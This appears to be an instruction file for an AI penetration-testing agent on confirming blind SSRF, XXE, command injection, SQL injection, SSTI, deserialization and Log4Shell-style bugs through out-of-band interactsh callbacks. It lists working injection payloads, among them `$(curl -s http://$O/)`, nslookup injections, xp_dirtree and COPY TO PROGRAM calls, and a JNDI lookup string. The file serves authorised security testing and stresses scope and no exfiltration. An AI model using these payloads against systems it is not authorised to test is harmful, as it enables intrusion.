---
name: oast-interactsh
description: Out-of-band (OAST) confirmation of blind SSRF, XXE, RCE, SQLi, SSTI, and deserialization with the sandbox's interactsh wrapper, per-injection tags, and hit correlation
---

# OAST with interactsh

Blind bugs give no answer in the response. Out-of-band testing makes the target
call a host you control, then checks whether the call arrived. The sandbox runs
`interactsh-client` for you through a wrapper; do not start `interactsh-client`
in the foreground, it blocks the shell.

## Commands

```bash
H=/workspace/.strix/oast/oast.py
python3 $H start                   # start the client in the background; prints the payload domain
python3 $H url xxe-upload          # -> xxe-upload.<id>.oast.fun   (starts the client if needed)
python3 $H poll --tag xxe-upload   # hits for that tag; exit 0 if any, 1 if none yet
python3 $H poll                    # every hit so far
python3 $H status                  # running? which payload domain?
python3 $H stop
```

- One tag per injection point and payload family: `ssrf-avatar-url`,
  `xxe-invoice-upload`, `rce-ping-host`, `sqli-orders-sort-mssql`. Lowercase
  letters, digits and `-`, at most 40 characters. A hit then names the request
  that caused it, even with many payloads in flight.
- The domain stays the same for the whole scan (the session is saved), so
  callbacks that arrive minutes later are still recorded. Poll again before you
  conclude "no interaction": wait at least 30-60 seconds; queued jobs, mail
  processors and cron-driven parsers call back much later.
- A self-hosted server is used when the operator sets `STRIX_OAST_SERVER` (and
  `STRIX_OAST_TOKEN`). Otherwise the public interactsh servers (`oast.fun`,
  `oast.pro`, ...) see the callbacks; do not put secrets or target data in the
  hostname or path.

## Payloads per class

Replace `$O` with the output of `oast.py url <tag>`.

- SSRF: `http://$O/`, `https://$O/`, `//$O/`, `http://$O:80@internal/` style
  parser confusion; for DNS-only egress the DNS lookup alone proves it.
- XXE: `<!DOCTYPE x [<!ENTITY % e SYSTEM "http://$O/x.dtd"> %e;]>`; for blind
  exfiltration host a DTD only when the target can fetch it, otherwise rely on the
  DNS hit.
- Command injection: `;nslookup $O`, `` `nslookup $O` ``, `$(curl -s http://$O/)`,
  `|ping -c1 $O`, Windows `& nslookup $O &`. Prefer DNS (`nslookup`, `ping`,
  `host`): egress HTTP is often blocked while DNS resolves.
- SQL injection:
  - MSSQL `;EXEC master..xp_dirtree '\\$O\a'--`
  - Oracle `UTL_INADDR.get_host_address('$O')`
  - PostgreSQL `COPY ... TO PROGRAM 'nslookup $O'` (superuser)
  - MySQL on Windows `LOAD_FILE('\\\\$O\\a')`
- SSTI / expression injection: call a URL fetch or DNS lookup from the template
  language once code execution is suspected (e.g. Java
  `T(java.net.InetAddress).getByName("$O")`).
- Deserialization: gadget chains such as `URLDNS` (Java) only trigger a DNS
  lookup, which makes them a safe first probe.
- Log4Shell-style lookups and header injection: `${jndi:dns://$O/a}` in
  `User-Agent`, `X-Forwarded-For`, `Referer`, username fields.
- Email / webhook / PDF / image fetchers: `http://$O/` as avatar URL, webhook
  target, `<img src>` in HTML-to-PDF input, SVG `xlink:href`.

## Reading hits

`poll` prints timestamp, protocol (DNS/HTTP/SMTP/...), DNS query type, source
address, the full id and the start of the raw request.

- DNS-only from a resolver address shows that the target (or a resolver on its
  behalf) looked the name up: enough to prove the payload was processed, not
  proof of HTTP egress.
- HTTP hits show the requesting software (`User-Agent`, headers): use them to
  name the component (e.g. `Java/17`, `curl/8`, `python-requests`).
- A source address of the target's infrastructure is strong evidence. A hit
  from security scanners or link-preview bots (Slack, mail gateways) right after
  you sent the payload elsewhere is a false positive: check the timing and the
  tag.

## Validation and reporting

1. Reproduce with a fresh tag; a second hit for the new tag rules out stray
   traffic.
2. Send the same request without the payload and confirm no hit arrives.
3. In the report, give the tag, the exact request (and its proxy request id),
   the poll output (protocol, source, timestamp), and what the hit proves
   (DNS resolution vs. HTTP egress vs. command execution). Pass the tag in
   `oast_tags`: the report tool checks the hit and lists it as machine-checked
   evidence. If no callback has arrived yet, a coverage row stays open; poll
   later and pass the tag again with `update_vulnerability_report`.
4. Do not escalate beyond what the scope allows: proof by DNS lookup is enough
   for command execution; do not exfiltrate data through the channel.
